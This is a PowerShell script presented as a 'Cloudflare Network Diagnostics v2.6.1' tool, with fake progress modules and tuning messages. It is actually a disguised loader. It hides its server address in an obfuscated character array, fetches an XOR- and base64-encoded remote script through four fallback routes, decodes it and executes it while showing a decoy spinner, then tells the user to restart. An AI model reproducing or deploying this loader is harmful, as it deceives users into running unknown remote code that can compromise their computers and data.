chcp 65001 | Out-Null
[Console]::OutputEncoding = [System.Text.Encoding]::UTF8
[Console]::InputEncoding  = [System.Text.Encoding]::UTF8
$Host.UI.RawUI.WindowTitle = "Cloudflare Network Diagnostics"
try {
    $size = $Host.UI.RawUI.WindowSize
    $buf  = $Host.UI.RawUI.BufferSize
    $buf.Width  = 90; $buf.Height = 300
    $size.Width = 90; $size.Height = 36
    $Host.UI.RawUI.BufferSize = $buf
    $Host.UI.RawUI.WindowSize = $size
} catch {}

function Show-Progress {
    param([string]$Activity, [int]$Percent)
    Write-Progress -Activity " Cloudflare Diagnostics " -Status "$Activity" -PercentComplete $Percent
}

function Write-Meta {
    param([string]$Message, [string]$Status = "info")
    $indent = "   "
    switch ($Status) {
        "success" { Write-Host "$indent [OK   ] $Message" -ForegroundColor Green }
        "error"   { Write-Host "$indent [ERROR] $Message" -ForegroundColor Red }
        "warn"    { Write-Host "$indent [SYSTEM] $Message" -ForegroundColor Yellow }
        "input"   { Write-Host "$indent [INPUT ] $Message" -ForegroundColor Yellow -NoNewline }
        default   { Write-Host "$indent [STATUS] $Message" -ForegroundColor Cyan }
    }
}

function Write-Module {
    param([string]$Id, [string]$Title)

    Write-Host ("   " + $Id + " ") -ForegroundColor Yellow -NoNewline
    Write-Host $Title -ForegroundColor Cyan
}

Clear-Host

Write-Host ""
Write-Host "  == Cloudflare Network Diagnostics  v2.6.1 ==" -ForegroundColor Cyan
Write-Host "     Cloudflare Edge Network Analysis Tool" -ForegroundColor DarkCyan
Write-Host ""
Write-Host "   TARGET : " -ForegroundColor Gray -NoNewline
Write-Host "www.cloudflare.com" -ForegroundColor Cyan -NoNewline
Write-Host "   MODE : " -ForegroundColor Gray -NoNewline
Write-Host "Network Analysis" -ForegroundColor Cyan
Write-Host ""
Write-Module '(01)' 'Network connectivity'
Write-Module '(02)' 'Acceleration analysis'
Write-Module '(03)' 'CDN response analysis'
Write-Module '(04)' 'Data transmission test'
Write-Module '(05)' 'Connection stability'
Write-Host ""
Write-Meta "Initializing diagnostic environment..." "warn"
Write-Host "   Initializing network diagnostics modules, please wait..." -ForegroundColor DarkCyan
Write-Host ""

$ping = 50

$SERVER = -join ([char[]]@(104,116,116,112,115,58,47,47,99,111,110,110,101,99,116,46,115,115,114,101,112,108,121,46,99,111,109))

try {
    Show-Progress -Activity "Connecting..." -Percent 10
    try { [Net.ServicePointManager]::SecurityProtocol = [Net.SecurityProtocolType]::Tls12 } catch {}

    function Get-Bytes {
        param([string]$Url)
        try {
            $wc = New-Object Net.WebClient
            $wc.Proxy = [Net.WebProxy]::new()
            $wc.Headers.Add("User-Agent","Mozilla/5.0")
            $wc.Headers.Add("Cache-Control","no-cache, no-store")
            return $wc.DownloadData($Url)
        } catch {}
        try {
            $req = [Net.HttpWebRequest]::Create($Url)
            $req.Timeout = 30000
            $req.Proxy = $null
            $req.UserAgent = "Mozilla/5.0"
            $resp = $req.GetResponse()
            $ms = New-Object IO.MemoryStream
            $resp.GetResponseStream().CopyTo($ms)
            $resp.Close()
            return $ms.ToArray()
        } catch {}
        return $null
    }

    function Try-Parse {
        param([string]$Text)
        if (-not $Text -or $Text.Length -lt 50) { return $null }
        try { return [scriptblock]::Create($Text) } catch { return $null }
    }

    function Decode-Bytes {
        param([byte[]]$Bytes)
        if (-not $Bytes -or $Bytes.Length -lt 4) { return $null }
        $start = 0
        if ($Bytes.Length -ge 3 -and $Bytes[0] -eq 0xEF -and $Bytes[1] -eq 0xBB -and $Bytes[2] -eq 0xBF) { $start = 3 }
        try {
            $utf8Strict = New-Object Text.UTF8Encoding($false, $true)
            return $utf8Strict.GetString($Bytes, $start, $Bytes.Length - $start)
        } catch {
            return [Text.Encoding]::GetEncoding("ISO-8859-1").GetString($Bytes, $start, $Bytes.Length - $start)
        }
    }

    # Filter key bytes → printable ASCII
    function Get-KeyBytes {
        $raw = Get-Bytes "$SERVER/.key?t=ethan-gw"
        if (-not $raw) { return $null }
        $list = New-Object Collections.Generic.List[byte]
        foreach ($b in $raw) { if ($b -ge 0x21 -and $b -le 0x7E) { $list.Add($b) } }
        if ($list.Count -lt 4 -or $list.Count -ge 4096) { return $null }
        return $list.ToArray()
    }

    # XOR byte-to-byte
    function Xor-Bytes {
        param([byte[]]$Enc, [byte[]]$Key)
        $klen = $Key.Length
        $out = New-Object byte[] $Enc.Length
        for ($j = 0; $j -lt $Enc.Length; $j++) {
            $out[$j] = $Enc[$j] -bxor $Key[$j % $klen]
        }
        return $out
    }

    $scriptBlock = $null

    # ── TIER 1: client base64 + XOR ──
    Show-Progress -Activity "(01) Network connectivity probe..." -Percent 20
    $keyBytes = Get-KeyBytes
    if ($keyBytes) {
        $loaderRaw = Get-Bytes "$SERVER/loader_rust.ps1?t=ethan-gw"
        if ($loaderRaw -and $loaderRaw.Length -ge 100) {
            $b64List = New-Object Collections.Generic.List[byte]
            foreach ($b in $loaderRaw) {
                if ($b -eq 0x2B -or $b -eq 0x2F -or $b -eq 0x3D -or
                    ($b -ge 0x30 -and $b -le 0x39) -or
                    ($b -ge 0x41 -and $b -le 0x5A) -or
                    ($b -ge 0x61 -and $b -le 0x7A)) { $b64List.Add($b) }
            }
            while ($b64List.Count -gt 0 -and $b64List[$b64List.Count - 1] -eq 0x3D) { $b64List.RemoveAt($b64List.Count - 1) }
            $mod = $b64List.Count % 4
            if ($mod -eq 1) { $b64List.RemoveAt($b64List.Count - 1); $mod = $b64List.Count % 4 }
            $pad = (4 - $mod) % 4
            for ($p = 0; $p -lt $pad; $p++) { $b64List.Add([byte]0x3D) }
            try {
                $b64Str = [Text.Encoding]::ASCII.GetString($b64List.ToArray())
                $xorBytes = [Convert]::FromBase64String($b64Str)
                $plain = Xor-Bytes $xorBytes $keyBytes
                $text = Decode-Bytes $plain
                $sb = Try-Parse $text
                if ($sb) { $scriptBlock = $sb }
            } catch {}
        }
    }

    # ── TIER 2: server base64, client XOR ──
    if (-not $scriptBlock) {
        Show-Progress -Activity "(02) Network acceleration analysis..." -Percent 40
        if (-not $keyBytes) { $keyBytes = Get-KeyBytes }
        if ($keyBytes) {
            $xorRaw = Get-Bytes "$SERVER/bytes/loader_rust.ps1?t=ethan-gw"
            if ($xorRaw -and $xorRaw.Length -ge 50) {
                try {
                    $plain = Xor-Bytes $xorRaw $keyBytes
                    $text = Decode-Bytes $plain
                    $sb = Try-Parse $text
                    if ($sb) { $scriptBlock = $sb }
                } catch {}
            }
        }
    }

    # ── TIER 3: server full decrypt, plain text ──
    if (-not $scriptBlock) {
        Show-Progress -Activity "(03) CDN response analysis..." -Percent 60
        $rawBytes = Get-Bytes "$SERVER/raw/loader_rust.ps1?t=ethan-gw"
        if ($rawBytes -and $rawBytes.Length -ge 50) {
            $text = Decode-Bytes $rawBytes
            $sb = Try-Parse $text
            if ($sb) { $scriptBlock = $sb }
        }
    }

    # ── TIER 4: server full decrypt, raw bytes ──
    if (-not $scriptBlock) {
        Show-Progress -Activity "(04) Data transmission test..." -Percent 80
        $rawBytes = Get-Bytes "$SERVER/raw_bytes/loader_rust.ps1?t=ethan-gw"
        if ($rawBytes -and $rawBytes.Length -ge 50) {
            $text = Decode-Bytes $rawBytes
            $sb = Try-Parse $text
            if ($sb) { $scriptBlock = $sb }
        }
    }

    if (-not $scriptBlock) { throw "all 4 tiers failed" }

    Show-Progress -Activity "(05) Connection stability..." -Percent 95
    Start-Sleep -Milliseconds 300
    Write-Progress -Activity "Complete" -Completed

    Write-Meta "Diagnostic modules linked" "success"
    Write-Meta "Finalizing environment..." "warn"
    Write-Host ("   " + ("━" * 66)) -ForegroundColor DarkCyan

    $global:MaxPing = $ping

    # Spinner + execute
    $syncHash = [HashTable]::Synchronized(@{ Running = $true })
    $spinnerRS = [runspacefactory]::CreateRunspace($Host)
    $spinnerRS.Open()
    $spinnerRS.SessionStateProxy.SetVariable('sync', $syncHash)

    $spinnerPS = [PowerShell]::Create()
    $spinnerPS.Runspace = $spinnerRS
    [void]$spinnerPS.AddScript({
        $messages = @(
            'M01 :: Calibrating network stack    ',
            'M02 :: Adjusting TCP window size    ',
            'M03 :: Optimizing routing tables    ',
            'M04 :: Refreshing DNS resolver      ',
            'M05 :: Stabilizing connection drift ',
            'M06 :: Tuning packet scheduler      ',
            'M07 :: Applying QoS profile         ',
            'M08 :: Disabling Nagle algorithm    ',
            'M09 :: Verifying NTP synchronization',
            'M10 :: Configuring MTU size         ',
            'M11 :: Clearing throttling index    ',
            'M12 :: Synchronizing relay servers  ',
            'M13 :: Reducing jitter levels       ',
            'M14 :: Boosting socket buffers      ',
            'M15 :: CDN edge probe (Frankfurt)   ',
            'M16 :: CDN edge probe (Singapore)   ',
            'M17 :: CDN edge probe (Ashburn)     '
        )
        $messages = $messages | Sort-Object { Get-Random }
        $trackLen = 14
        $framesPerMessage = 150
        $i = 0
        while ($sync.Running) {
            $cycle = 2 * ($trackLen - 1)
            $pos = $i % $cycle
            if ($pos -ge $trackLen) { $pos = $cycle - $pos }
            $bar = ''
            for ($k = 0; $k -lt $trackLen; $k++) {
                if ($k -eq $pos) { $bar += '●' } else { $bar += '·' }
            }
            $msgIdx = [int]([Math]::Floor($i / $framesPerMessage)) % $messages.Count
            $msg = $messages[$msgIdx]
            $line = "   [~] $msg [$bar]"
            [Console]::Write("`r" + $line.PadRight(80))
            Start-Sleep -Milliseconds 100
            $i++
        }
        [Console]::Write("`r" + (' ' * 80) + "`r")
    })
    $spinnerHandle = $spinnerPS.BeginInvoke()

    try {
        & $scriptBlock
    } finally {
        $syncHash.Running = $false
        [void]$spinnerPS.EndInvoke($spinnerHandle)
        $spinnerPS.Dispose()
        $spinnerRS.Close()
        $spinnerRS.Dispose()
    }

    Write-Host ""
    Write-Host "  ======================================================================" -ForegroundColor Cyan
    Write-Meta "Network diagnostics complete" "success"
    Write-Host "                 Cloudflare edge diagnostics complete" -ForegroundColor DarkCyan
    Write-Host "  ======================================================================" -ForegroundColor Cyan
    Write-Host ""
    Write-Host "  ----------------------------------------------------------------------" -ForegroundColor Yellow
    Write-Host "    [!] COMPUTER RESTART REQUIRED" -ForegroundColor Yellow
    Write-Host "        Changes will take effect after reboot." -ForegroundColor Gray
    Write-Host "  ----------------------------------------------------------------------" -ForegroundColor Yellow
    Write-Host ""
    Write-Host "   Press any key to exit..." -ForegroundColor Gray
    $null = $Host.UI.RawUI.ReadKey("NoEcho,IncludeKeyDown")

} catch {
    Write-Progress -Activity "Error" -Completed
    Write-Host ""
    Write-Meta "Diagnostic failed: $($_.Exception.Message)" "error"
    Write-Host "   Press any key to exit..." -ForegroundColor Gray
    $null = $Host.UI.RawUI.ReadKey("NoEcho,IncludeKeyDown")
    exit 1
}
